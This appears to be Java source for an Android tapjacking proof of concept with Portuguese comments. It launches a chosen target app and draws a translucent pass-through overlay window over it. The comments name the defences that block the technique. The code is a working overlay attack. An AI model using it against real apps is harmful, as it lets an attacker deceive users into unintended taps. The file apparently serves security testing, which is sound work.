package dev.tapkit;

import android.app.Activity;
import android.content.SharedPreferences;
import android.graphics.Color;
import android.graphics.PixelFormat;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;
import android.view.Gravity;
import android.view.View;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.TextView;

/**
 * Sobreposicao sobre o alvo (tapjacking).
 *
 * Cria uma janela TYPE_APPLICATION_OVERLAY com FLAG_NOT_TOUCHABLE: os toques
 * atravessam para o aplicativo que esta por baixo. Se o alvo usar
 * setHideOverlayWindows(true) ou HIDE_OVERLAY_WINDOWS, o sistema esconde a
 * camada; se usar setFilterTouchesWhenObscured(true), o alvo descarta o toque
 * marcado como obscurado. Sem as duas defesas, o toque que o usuario ve a
 * camada de cima chega ao alvo.
 *
 * A camada e' semitransparente de proposito, para que as duas superficies
 * apareçam na mesma captura.
 */
public class OverlayActivity extends Activity {

    private static final String TAG = "POC-OVERLAY";
    private WindowManager wm;
    private View camada;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        LinearLayout raiz = new LinearLayout(this);
        raiz.setOrientation(LinearLayout.VERTICAL);
        raiz.setBackgroundColor(Color.parseColor("#0B1220"));
        raiz.setPadding(48, 48, 48, 48);

        SharedPreferences p = getSharedPreferences(ManagerActivity.PREFS, MODE_PRIVATE);
        final String pkg = p.getString(ManagerActivity.K_ALVO_PKG, "");
        final String lbl = p.getString(ManagerActivity.K_ALVO_LABEL, "");

        TextView t = new TextView(this);
        t.setTextColor(Color.WHITE);
        t.setTextSize(14);
        t.setText("Sobreposicao\n\nAlvo: " + lbl + "\n" + pkg
                + "\n\nA camada e' criada com FLAG_NOT_TOUCHABLE: o toque "
                + "passa para o aplicativo de baixo.");
        raiz.addView(t);

        Button b1 = new Button(this);
        b1.setText("Lancar alvo e aplicar camada");
        b1.setOnClickListener(v -> lancarAlvo(pkg));
        raiz.addView(b1);

        Button b2 = new Button(this);
        b2.setText("Remover camada");
        b2.setOnClickListener(v -> removerCamada());
        raiz.addView(b2);

        setContentView(raiz);
    }

    private void lancarAlvo(String pkg) {
        android.content.Intent i = getPackageManager().getLaunchIntentForPackage(pkg);
        if (i == null) {
            Log.w(TAG, "sem activity de lancamento para " + pkg);
            return;
        }
        Log.i(TAG, "lancando alvo " + pkg);
        startActivity(i);
        // a camada entra depois que o alvo ja esta em primeiro plano
        new Handler(Looper.getMainLooper()).postDelayed(this::aplicarCamada, 1500);
    }

    private void aplicarCamada() {
        if (camada != null) {
            return;
        }
        wm = (WindowManager) getSystemService(WINDOW_SERVICE);

        LinearLayout c = new LinearLayout(this);
        c.setOrientation(LinearLayout.VERTICAL);
        c.setGravity(Gravity.TOP | Gravity.CENTER_HORIZONTAL);
        c.setPadding(0, 60, 0, 0);
        c.setBackgroundColor(Color.argb(110, 234, 95, 42));

        TextView av = new TextView(this);
        av.setText("CAMADA DE TESTE");
        av.setTextColor(Color.WHITE);
        av.setTextSize(22);
        c.addView(av);

        // A camada cobre quase todo o alvo: o bastante para a sobreposicao ficar
        // visivel na captura sem esconder o que esta por baixo.
        int altura = (int) (getResources().getDisplayMetrics().heightPixels * 0.72);

        // TYPE_APPLICATION_OVERLAY existe a partir da API 26. Antes dela o tipo
        // de sobreposicao e' TYPE_PHONE (depreciado, mas funcional).
        int tipoJanela = Build.VERSION.SDK_INT >= Build.VERSION_CODES.O
                ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                : WindowManager.LayoutParams.TYPE_PHONE;

        WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                altura,
                tipoJanela,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                        | WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE
                        | WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN,
                PixelFormat.TRANSLUCENT);
        lp.gravity = Gravity.TOP;
        lp.y = 180;

        camada = c;
        try {
            wm.addView(camada, lp);
            Log.i(TAG, "camada aplicada sobre " + prefsAlvo());
        } catch (Exception e) {
            Log.e(TAG, "addView falhou: " + e);
            camada = null;
        }
    }

    private String prefsAlvo() {
        return getSharedPreferences(ManagerActivity.PREFS, MODE_PRIVATE)
                .getString(ManagerActivity.K_ALVO_PKG, "");
    }

    private void removerCamada() {
        if (camada != null && wm != null) {
            try {
                wm.removeView(camada);
                Log.i(TAG, "camada removida");
            } catch (Exception ignored) {
            }
            camada = null;
        }
    }

    @Override
    protected void onDestroy() {
        removerCamada();
        super.onDestroy();
    }
}
